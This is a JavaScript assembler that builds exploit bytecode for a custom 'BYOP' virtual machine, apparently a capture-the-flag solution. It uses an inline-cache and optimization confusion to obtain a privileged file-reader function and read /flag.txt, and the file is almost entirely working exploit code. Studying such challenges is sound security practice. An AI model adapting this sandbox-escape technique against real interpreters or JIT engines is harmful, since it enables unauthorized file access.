// Bytecode Assembler for the BYOP VM

// Constants
const OPCODES = {
    LOAD_CONST: 0x01,      // dest_reg, const_idx
    LOAD_GLOBAL: 0x02,     // dest_reg, const_idx (const must be "caps")
    GET_PROP: 0x20,        // dest_reg, src_reg, key
    GET_METHOD: 0x21,      // dest_fn, dest_this, src_reg, key
    CALL: 0x30,            // dest_reg, fn_reg, this_reg, arg_count, arg_regs...
    RETURN: 0x31,          // reg
    RETURN_UNDEF: 0x32,    // (no args)
    JUMP: 0x60,            // offset (2 bytes, signed little-endian)
    JUMP_IF: 0x61,         // cond_reg, offset (2 bytes)
    ADD: 0x40,             // dest_reg, src_reg1, src_reg2
    OPTIMIZE: 0x70,        // obj_reg, key
};

const TYPE_FLOAT64 = 1;
const TYPE_STRING = 2;

function encodeFloat64(val) {
    const buf = Buffer.alloc(8);
    buf.writeDoubleLE(val);
    return [...buf];
}

function encodeString(str) {
    const strBytes = Buffer.from(str, 'utf8');
    const lenBytes = [strBytes.length & 0xff, (strBytes.length >> 8) & 0xff];
    return [TYPE_STRING, ...lenBytes, ...strBytes];
}

function encodeFloat(val) {
    return [TYPE_FLOAT64, ...encodeFloat64(val)];
}

function signedOffset(offset) {
    // Convert to signed 16-bit little-endian
    if (offset < 0) offset = 0x10000 + offset;
    return [offset & 0xff, (offset >> 8) & 0xff];
}

// Build the exploit bytecode
function buildExploit() {
    // Constants:
    // 0: "caps" - to load the global
    // 1: "/flag.txt" - path to read
    // 2: 0.0 - counter initial value
    // 3: 1.0 - increment value
    
    const constants = [
        encodeString("caps"),
        encodeString("/flag.txt"),
        encodeFloat(0.0),
        encodeFloat(1.0),
    ];
    
    // Register allocation:
    // r0: caps global
    // r1: IO object (F7)
    // r2: file reader function
    // r3: this for function call
    // r4: result of call
    // r5: "/flag.txt" path string
    // r6: counter
    // r7: 1.0 increment
    
    const numRegs = 8;
    const numConsts = 4;
    
    // Build code section
    let code = [];
    
    // Initialize registers
    code.push(OPCODES.LOAD_GLOBAL, 0, 0);   // r0 = globals["caps"]
    code.push(OPCODES.LOAD_CONST, 5, 1);     // r5 = "/flag.txt"
    code.push(OPCODES.LOAD_CONST, 6, 2);     // r6 = 0.0 (counter)
    code.push(OPCODES.LOAD_CONST, 7, 3);     // r7 = 1.0
    
    // Get IO object from caps
    code.push(OPCODES.GET_PROP, 1, 0, 3);    // r1 = r0[3] = F7 (IO object)
    
    // LOOP label is here (offset 16 from code start)
    const loopStart = code.length;
    
    // Get file reader with inline cache
    // First time: primes cache, returns F1
    // Second time: cache hit, returns F0!
    code.push(OPCODES.GET_METHOD, 2, 3, 1, 10);  // r2, r3 = r1[10]
    
    // If counter != 0, jump to DONE
    const jumpIfPos = code.length;
    code.push(OPCODES.JUMP_IF, 6, 0, 0);     // placeholder offset
    
    // OPTIMIZE - this reorders slots in F5
    code.push(OPCODES.OPTIMIZE, 1, 10);       // optimize r1[10]
    
    // Increment counter
    code.push(OPCODES.ADD, 6, 6, 7);          // r6 = r6 + r7
    
    // Jump back to LOOP
    const jumpPos = code.length;
    code.push(OPCODES.JUMP, 0, 0);            // placeholder offset
    
    // DONE label
    const donePos = code.length;
    
    // Call the file reader with "/flag.txt"
    code.push(OPCODES.CALL, 4, 2, 3, 1, 5);   // r4 = r2(r3, r5)
    
    // Return result
    code.push(OPCODES.RETURN, 4);              // return r4
    
    // Fix up jump offsets
    // JUMP_IF at jumpIfPos+1 should jump to donePos
    // After reading JUMP_IF (4 bytes), PC is at jumpIfPos+4
    // Need to jump to donePos, so offset = donePos - (jumpIfPos + 4)
    const jumpIfOffset = donePos - (jumpIfPos + 4);
    code[jumpIfPos + 2] = jumpIfOffset & 0xff;
    code[jumpIfPos + 3] = (jumpIfOffset >> 8) & 0xff;
    
    // JUMP at jumpPos should jump to loopStart
    // After reading JUMP (3 bytes), PC is at jumpPos+3
    // Need to jump to loopStart, so offset = loopStart - (jumpPos + 3)
    const jumpOffset = loopStart - (jumpPos + 3);
    const jumpOffsetBytes = signedOffset(jumpOffset);
    code[jumpPos + 1] = jumpOffsetBytes[0];
    code[jumpPos + 2] = jumpOffsetBytes[1];
    
    // Build header
    const header = [numRegs, numConsts];
    
    // Build constants section
    const constsBytes = constants.flat();
    
    // Combine all parts
    const bytecode = [...header, ...constsBytes, ...code];
    
    console.log("Header:", header);
    console.log("Constants bytes:", constsBytes.length, "bytes");
    console.log("Code bytes:", code.length, "bytes");
    console.log("Total:", bytecode.length, "bytes");
    console.log("");
    console.log("Loop start offset:", loopStart);
    console.log("JUMP_IF offset:", jumpIfOffset);
    console.log("JUMP offset:", jumpOffset);
    console.log("");
    
    // Convert to hex string
    const hexString = bytecode.map(b => b.toString(16).padStart(2, '0')).join('');
    console.log("Hex bytecode:");
    console.log(hexString);
    
    return hexString;
}

buildExploit();
